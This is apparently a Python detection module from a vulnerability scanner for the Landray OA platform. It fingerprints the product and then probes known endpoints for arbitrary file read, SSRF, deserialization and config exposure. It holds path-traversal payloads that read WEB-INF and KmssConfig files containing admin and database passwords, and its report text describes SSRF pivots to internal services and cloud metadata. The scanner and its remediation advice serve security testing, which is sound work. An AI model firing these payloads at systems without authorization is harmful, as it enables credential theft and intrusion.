"""蓝凌OA (Landray) 检测 POC

蓝凌OA是国内大型企业/政府常用的知识管理与协同办公平台。
覆盖：
  - 任意文件读取 (多个接口路径穿越)
  - SSRF (代理接口)
  - 敏感信息泄露 (配置文件/数据库密码)
  - 反序列化入口 (TreeNode 接口)
"""

from typing import Optional
from urllib.parse import urljoin

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class LandrayOAPOC(BasePOC):
    tags = ["landray", "oa", "java", "rce", "info_leak", "cms"]
    name = "蓝凌OA (Landray) 文件读取/SSRF"
    severity = SEVERITY_CRITICAL
    category = "信息泄露"

    FINGERPRINT_PATHS = [
        "/", "/sys/", "/sys/login.jsp",
        "/sys/index.jsp", "/ekp/", "/ekp/sys/",
        "/ekp/login.jsp", "/ekp/index.jsp",
        "/images/", "/favicon.ico",
    ]

    VULN_PATHS = [
        # 任意文件读取 (CVE-2022-24095 等)
        ("/sys/ui/extend/varkind/custom.jsp?var=../../WEB-INF/web.xml",
         ["<servlet", "web-app"], "任意文件读取 WEB-INF/web.xml"),
        ("/sys/ui/extend/varkind/custom.jsp?var=../../WEB-INF/KmssConfig/admin.properties",
         ["password", "driver", "admin"], "任意文件读取 管理员配置"),
        # SSRF 入口
        ("/sys/proxy/sys_ui_proxy.do", ["proxy", "url", "redirect"], "SSRF 代理接口"),
        ("/ekp/sys/proxy/sys_ui_proxy.do", ["proxy", "url"], "SSRF 代理接口 (ekp)"),
        # 反序列化接口
        ("/sys/json/deserialize.do", ["json", "serial", "deserialize"], "反序列化入口"),
        # 敏感信息
        ("/sys/WEB-INF/web.xml", ["<servlet", "web-app"], "WEB-INF/web.xml 直接暴露"),
        ("/ekp/WEB-INF/KmssConfig/kmssconfig.properties", ["password", "jdbc", "driver"], "数据库配置暴露"),
        ("/sys/webservice/", ["webservice", "wsdl", "service"], "WebService 接口暴露"),
        # 用户/组织信息
        ("/sys/org/search.do", ["org", "search", "user"], "组织查询接口"),
        ("/ekp/sys/profile/userphoto/", ["user", "photo", "profile"], "用户头像接口 (SSRF)"),
    ]

    LR_INDICATORS = [
        "landray", "Landray", "蓝凌",
        "/ekp/",
        "蓝凌OA", "蓝凌软件",
        "KmssConfig",
        "蓝凌知识管理",
        "/sys/ui/extend/",
    ]

    async def check(self) -> Optional[bool]:
        target = self.target.url.rstrip("/")

        is_landray = False
        for fp_path in self.FINGERPRINT_PATHS:
            url = urljoin(target, fp_path)
            resp = await self.http.get(url)
            if not resp:
                continue
            text = resp.get("text", "")
            headers = resp.get("headers", {})
            status = resp.get("status", 0)
            if status != 200:
                continue

            combined = text + str(headers)
            if any(ind.lower() in combined.lower() for ind in self.LR_INDICATORS):
                is_landray = True
                break

            # Cookie 特征
            for ck in resp.get("cookies", {}):
                if any(p in ck.upper() for p in ["EKP_", "LANDRAY", "KMSS", "JSESSIONID_EKP"]):
                    is_landray = True
                    break

            # Server header
            server = headers.get("Server", "")
            if "Landray" in server or "ekp" in server.lower():
                is_landray = True
                break

            if is_landray:
                break

        if not is_landray:
            return None

        self.logger.log("  [Landray] 检测到蓝凌OA，开始漏洞探测...")
        findings = []

        for path, keywords, desc in self.VULN_PATHS:
            url = urljoin(target, path)
            resp = await self.http.get(url, use_cache=False)
            if not resp:
                continue
            text = resp.get("text", "")
            status = resp.get("status", 0)

            if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                findings.append({"url": url, "desc": desc, "snippet": text[:400]})

        if findings:
            file_read_found = any("任意文件读取" in f["desc"] for f in findings)
            ssrf_found = any("SSRF" in f["desc"] for f in findings)
            deser_found = any("反序列化" in f["desc"] for f in findings)

            detail_lines = [f"蓝凌OA 存在 {len(findings)} 处漏洞/敏感暴露："]
            for f in findings:
                detail_lines.append(f"  - {f['url']} -> {f['desc']}")

            if file_read_found:
                detail_lines.append(
                    "\n任意文件读取可导致：\n"
                    "  - 读取 WEB-INF 获取系统配置和数据库密码\n"
                    "  - 读取 KmssConfig/admin.properties 获取管理员信息\n"
                    "  - 读取 /etc/passwd 获取系统用户"
                )
            if ssrf_found:
                detail_lines.append(
                    "\nSSRF 代理接口可被利用：\n"
                    "  - 探测内网服务和端口\n"
                    "  - 攻击内网中间件（Redis/MySQL/MongoDB）\n"
                    "  - 访问云元数据接口（169.254.169.254）"
                )
            if deser_found:
                detail_lines.append(
                    "\n反序列化接口暴露！可通过构造恶意序列化数据实现 RCE。"
                )

            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=self.name,
                severity=SEVERITY_CRITICAL,
                target=target,
                detail="\n".join(detail_lines),
                evidence=findings[0]["snippet"],
                solution=(
                    "1. 升级蓝凌OA到最新安全补丁版本\n"
                    "2. 修复自定义 JSP 中的路径穿越漏洞（custom.jsp）\n"
                    "3. 对代理接口 sys_ui_proxy.do 添加 URL 白名单限制\n"
                    "4. 禁用反序列化接口或添加严格认证\n"
                    "5. 禁止直接访问 WEB-INF 目录\n"
                    "6. 配置 WAF 拦截路径穿越和 SSRF 攻击"
                ),
            ))
            return True

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}（指纹确认）",
            severity=SEVERITY_HIGH,
            target=target,
            detail="确认目标为蓝凌OA，但未通过无危害探测确认具体漏洞。建议手工验证。",
            evidence="蓝凌OA 指纹已确认",
            solution="确认版本后查找对应 CVE，手工验证并升级到最新安全补丁版本",
        ))
        return True
